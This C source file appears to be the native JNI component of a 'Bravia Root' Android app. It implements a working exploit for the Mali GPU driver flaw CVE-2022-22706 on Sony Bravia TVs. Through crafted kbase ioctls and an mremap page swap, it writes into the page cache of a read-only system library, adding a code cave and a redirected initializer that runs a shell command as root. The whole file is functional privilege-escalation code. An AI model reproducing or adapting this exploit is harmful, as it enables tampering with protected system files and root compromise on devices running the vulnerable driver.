/*
 * braviaroot.c - JNI helper for the Bravia Root app.
 *
 * Patches /system/lib/libdumpstateutil.so in the page cache using
 * CVE-2022-22706 (Mali Midgard kbase r28p0 / UK 11.13, Sony Bravia ATV3,
 * kernel 4.9.125):
 *   - 0x5b64 (unused soft-float helpers): 340-byte constructor stub that
 *     forks and execs "/system/bin/sh -c '<idempotent iptables REDIRECT>'"
 *     as uid 0 in u:r:dumpstate:s0, then tail-calls the original ctor.
 *   - 0x7cf8 (.init_array entry): 0x26c5 -> 0x5b64
 * The two touched pages are mlocked so memory pressure cannot evict them
 * before dumpstate loads the library. RAM-only: a reboot reverts it.
 */
#define _GNU_SOURCE
#define _FILE_OFFSET_BITS 64

#include <jni.h>
#include <android/log.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <pthread.h>
#include <sched.h>

#include "patch_data.h"

#define TAG "BraviaRootNative"
#define LOGI(...) __android_log_print(ANDROID_LOG_INFO,  TAG, __VA_ARGS__)
#define LOGE(...) __android_log_print(ANDROID_LOG_ERROR, TAG, __VA_ARGS__)

#define KBASE_UK 0x80
#define PAGE 0x1000

struct kbase_version_check { uint16_t major, minor; };
struct kbase_set_flags     { uint32_t create_flags; };

union kbase_alloc {
    struct { uint64_t va_pages, commit_pages, extension, flags; } in;
    struct { uint64_t flags, gpu_va; } out;
};
union kbase_import {
    struct { uint64_t flags, phandle; uint32_t type, padding; } in;
    struct { uint64_t flags, gpu_va, va_pages; } out;
};
struct kbase_user_buffer  { uint64_t ptr, length; };
struct kbase_jd_submit    { uint64_t addr; uint32_t nr_atoms, stride; };
struct kbase_soft_event   { uint64_t event; uint32_t new_status, padding; };
struct kbase_ext_resource { uint64_t ext_resource; };

struct kbase_jd_atom {
    uint64_t jc;
    uint64_t udata[2];
    uint64_t extres_list;
    uint16_t nr_extres;
    uint16_t compat_core_req;
    uint8_t  pre_dep[4];
    uint8_t  atom_number, prio, device_nr, padding;
    uint32_t core_req;
} __attribute__((packed));

#define IOCTL_VERSION     _IOWR(KBASE_UK,  0, struct kbase_version_check)
#define IOCTL_SET_FLAGS   _IOW (KBASE_UK,  1, struct kbase_set_flags)
#define IOCTL_MEM_ALLOC   _IOWR(KBASE_UK,  5, union kbase_alloc)
#define IOCTL_JOB_SUBMIT  _IOW (KBASE_UK,  2, struct kbase_jd_submit)
#define IOCTL_MEM_IMPORT  _IOWR(KBASE_UK, 22, union kbase_import)
#define IOCTL_SOFT_EVENT  _IOW (KBASE_UK, 28, struct kbase_soft_event)

#define IMPORT_USER_BUFFER 3
#define IMPORT_FLAGS_NO_GPU_WR (0x1u | 0x2u | 0x4u)
#define CORE_REQ_SOFT_EVENT_WAIT ((1u << 8) | ((1u << 9) | 5u))

static int      g_mali = -1;
static uint64_t g_event_gpu_va;
static uint8_t *g_event_map;
static void    *g_tracking;
static void    *g_pin[2];

/* Bring up a kbase context and a soft-event region used to force page pinning. */
static int mali_setup(void)
{
    struct kbase_version_check vc = { 11, 13 };
    struct kbase_set_flags     sf = { 0 };
    union kbase_alloc          alloc;

    g_mali = open("/dev/mali0", O_RDWR | O_CLOEXEC);
    if (g_mali < 0) { LOGE("open /dev/mali0: %s", strerror(errno)); return -1; }

    if (ioctl(g_mali, IOCTL_VERSION, &vc)) {
        LOGE("VERSION_CHECK: %s", strerror(errno)); return -2;
    }
    if (vc.major != 11 || vc.minor != 13) {
        LOGE("kbase version %u.%u != 11.13", vc.major, vc.minor); return -2;
    }
    if (ioctl(g_mali, IOCTL_SET_FLAGS, &sf)) {
        LOGE("SET_FLAGS: %s", strerror(errno)); return -3;
    }

    g_tracking = mmap(NULL, PAGE, PROT_READ, MAP_SHARED, g_mali, (off_t)(3ULL << 12));
    if (g_tracking == MAP_FAILED) {
        LOGE("tracking mmap: %s", strerror(errno)); return -4;
    }

    memset(&alloc, 0, sizeof alloc);
    alloc.in.va_pages = 1;
    alloc.in.commit_pages = 1;
    alloc.in.flags = 0xF;
    if (ioctl(g_mali, IOCTL_MEM_ALLOC, &alloc)) {
        LOGE("MEM_ALLOC: %s", strerror(errno)); return -5;
    }

    g_event_gpu_va = alloc.out.gpu_va;
    g_event_map = mmap(NULL, PAGE, PROT_READ | PROT_WRITE, MAP_SHARED,
                       g_mali, (off_t)g_event_gpu_va);
    if (g_event_map == MAP_FAILED) {
        LOGE("event mmap: %s", strerror(errno)); return -6;
    }
    return 0;
}

struct flush_ctx { void *s, *e; long rc; int core; };

static void *flush_thread(void *arg)
{
    struct flush_ctx *ctx = arg;
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(ctx->core, &s);
    if (sched_setaffinity(0, sizeof s, &s) != 0) { ctx->rc = -998; return NULL; }
    ctx->rc = syscall(0xf0002, ctx->s, ctx->e, 0);
    return NULL;
}

static int page_cache_write(const char *path, uint64_t off,
                            const uint8_t *bytes, size_t len)
{
    uint64_t page = off & ~0xFFFULL;
    char *file_map, *anon, *alias;
    struct kbase_user_buffer buf;
    union kbase_import       imp;
    struct kbase_ext_resource extres;
    struct kbase_jd_atom     atom;
    struct kbase_jd_submit   submit;
    struct kbase_soft_event  done;
    int fd, ok;

    fd = open(path, O_RDONLY);
    if (fd < 0) { LOGE("open target: %s", strerror(errno)); return -7; }
    file_map = mmap(NULL, PAGE, PROT_READ, MAP_SHARED, fd, (off_t)page);
    close(fd);
    if (file_map == MAP_FAILED) { LOGE("mmap target: %s", strerror(errno)); return -7; }

    anon = mmap(NULL, PAGE, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (anon == MAP_FAILED) { LOGE("anon mmap: %s", strerror(errno)); return -8; }

    buf.ptr = (uint64_t)(uintptr_t)anon;
    buf.length = PAGE;
    memset(&imp, 0, sizeof imp);
    imp.in.phandle = (uint64_t)(uintptr_t)&buf;
    imp.in.type    = IMPORT_USER_BUFFER;
    imp.in.flags   = IMPORT_FLAGS_NO_GPU_WR;
    if (ioctl(g_mali, IOCTL_MEM_IMPORT, &imp)) { LOGE("MEM_IMPORT: %s", strerror(errno)); return -8; }

    munmap(anon, PAGE);
    if (mremap(file_map, PAGE, PAGE, MREMAP_MAYMOVE | MREMAP_FIXED, anon) == MAP_FAILED) {
        LOGE("mremap: %s", strerror(errno)); return -8;
    }

    alias = mmap(NULL, PAGE, PROT_READ | PROT_WRITE, MAP_SHARED, g_mali, (off_t)imp.out.gpu_va);
    if (alias == MAP_FAILED) { LOGE("alias mmap: %s", strerror(errno)); return -8; }

    *g_event_map = 0;
    extres.ext_resource = imp.out.gpu_va;
    memset(&atom, 0, sizeof atom);
    atom.jc          = g_event_gpu_va;
    atom.extres_list = (uint64_t)(uintptr_t)&extres;
    atom.nr_extres   = 1;
    atom.atom_number = 1;
    atom.core_req    = CORE_REQ_SOFT_EVENT_WAIT;

    submit.addr    = (uint64_t)(uintptr_t)&atom;
    submit.nr_atoms = 1;
    submit.stride   = sizeof(atom);
    if (ioctl(g_mali, IOCTL_JOB_SUBMIT, &submit)) { LOGE("JOB_SUBMIT: %s", strerror(errno)); return -8; }
    usleep(150000);

    memcpy(alias + (off - page), bytes, len);
    ok = (memcmp(alias + (off - page), bytes, len) == 0);

    /* I-cache flush on the current core via the writable alias. */
    {
        register long r0 asm("r0") = (long)(alias + (off - page));
        register long r1 asm("r1") = (long)(alias + (off - page) + len);
        register long r2 asm("r2") = 0;
        register long r7 asm("r7") = 0xf0002;
        __asm__ volatile("svc #0" : "+r"(r0), "+r"(r1), "+r"(r2), "+r"(r7) :: "memory");
    }
    /* Invalidate I-cache on all 4 cores. */
    {
        pthread_t th[4];
        struct flush_ctx fctx[4];
        for (int c = 0; c < 4; c++) {
            fctx[c].s = alias + (off - page);
            fctx[c].e = (char *)alias + (off - page) + len;
            fctx[c].rc = -999;
            fctx[c].core = c;
            pthread_create(&th[c], NULL, flush_thread, &fctx[c]);
        }
        for (int c = 0; c < 4; c++) pthread_join(th[c], NULL);
        for (int c = 0; c < 4; c++)
            if (fctx[c].rc != 0) LOGE("flush core%d rc=%ld", c, fctx[c].rc);
    }
    /* Evict dirty L1 D lines so other cores fetch the new bytes. */
    {
        static volatile uint8_t sweep[4 * 4096 * 8];
        size_t s;
        for (s = 0; s < sizeof sweep; s += 64)
            ((volatile uint8_t *)sweep)[s] ^= 1;
        for (s = 0; s < sizeof sweep; s += 64)
            (void)((const volatile uint8_t *)sweep)[s];
    }

    done.event = g_event_gpu_va;
    done.new_status = 1;
    done.padding = 0;
    ioctl(g_mali, IOCTL_SOFT_EVENT, &done);

    /* Verify through a fresh read (same page-cache page). */
    {
        uint8_t check[340];
        if (len > sizeof check) len = sizeof check;
        fd = open(path, O_RDONLY);
        if (fd >= 0) {
            ssize_t n = pread(fd, check, len, (off_t)off);
            close(fd);
            if (n != (ssize_t)len || memcmp(check, bytes, len) != 0) ok = 0;
        } else {
            ok = 0;
        }
    }
    return ok ? 0 : -8;
}

static int patch_one(const char *path, uint64_t off, const uint8_t *bytes, size_t len)
{
    int rc = mali_setup();
    if (rc) return rc;
    rc = page_cache_write(path, off, bytes, len);
    if (g_mali >= 0) { close(g_mali); g_mali = -1; }
    return rc;
}

JNIEXPORT jint JNICALL Java_local_bravia_root_Native_setup(JNIEnv *env, jclass clazz)
{
    (void)env; (void)clazz;
    const char *lib = "/system/lib/libdumpstateutil.so";
    struct stat st;

    if (stat(lib, &st) != 0 || st.st_size != 36816) {
        LOGE("unexpected %s size %ld", lib, (long)st.st_size);
        return -10;
    }
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { LOGE("open lib: %s", strerror(errno)); return -10; }
    uint8_t cur[4] = { 0, 0, 0, 0 };
    ssize_t n = pread(fd, cur, 4, (off_t)INIT_OFF);
    close(fd);
    if (n != 4) return -10;
    uint32_t v = (uint32_t)cur[0] | ((uint32_t)cur[1] << 8) | ((uint32_t)cur[2] << 16) | ((uint32_t)cur[3] << 24);
    if (v != 0x000026c5u && v != 0x00005b64u) {
        LOGE("unexpected init_array entry 0x%08x", v);
        return -10;
    }

    int rc = patch_one(lib, CAVE_OFF, CAVE_BYTES, CAVE_LEN);
    if (rc) { LOGE("cave patch failed: %d", rc); return rc; }
    rc = patch_one(lib, INIT_OFF, INIT_BYTES, sizeof(INIT_BYTES));
    if (rc) { LOGE("init_array patch failed: %d", rc); return rc; }

    /* Keep both page-cache pages pinned for the lifetime of this process. */
    fd = open(lib, O_RDONLY);
    if (fd < 0) return -9;
    uint64_t pages[2] = { CAVE_OFF & ~0xFFFULL, INIT_OFF & ~0xFFFULL };
    for (int i = 0; i < 2; i++) {
        void *p = mmap(NULL, PAGE, PROT_READ, MAP_SHARED, fd, (off_t)pages[i]);
        if (p == MAP_FAILED) { LOGE("pin mmap: %s", strerror(errno)); close(fd); return -9; }
        if (mlock(p, PAGE) != 0) { LOGE("mlock: %s", strerror(errno)); close(fd); return -9; }
        g_pin[i] = p;
    }
    close(fd);
    LOGI("libdumpstateutil patch + mlock ok");
    return 0;
}
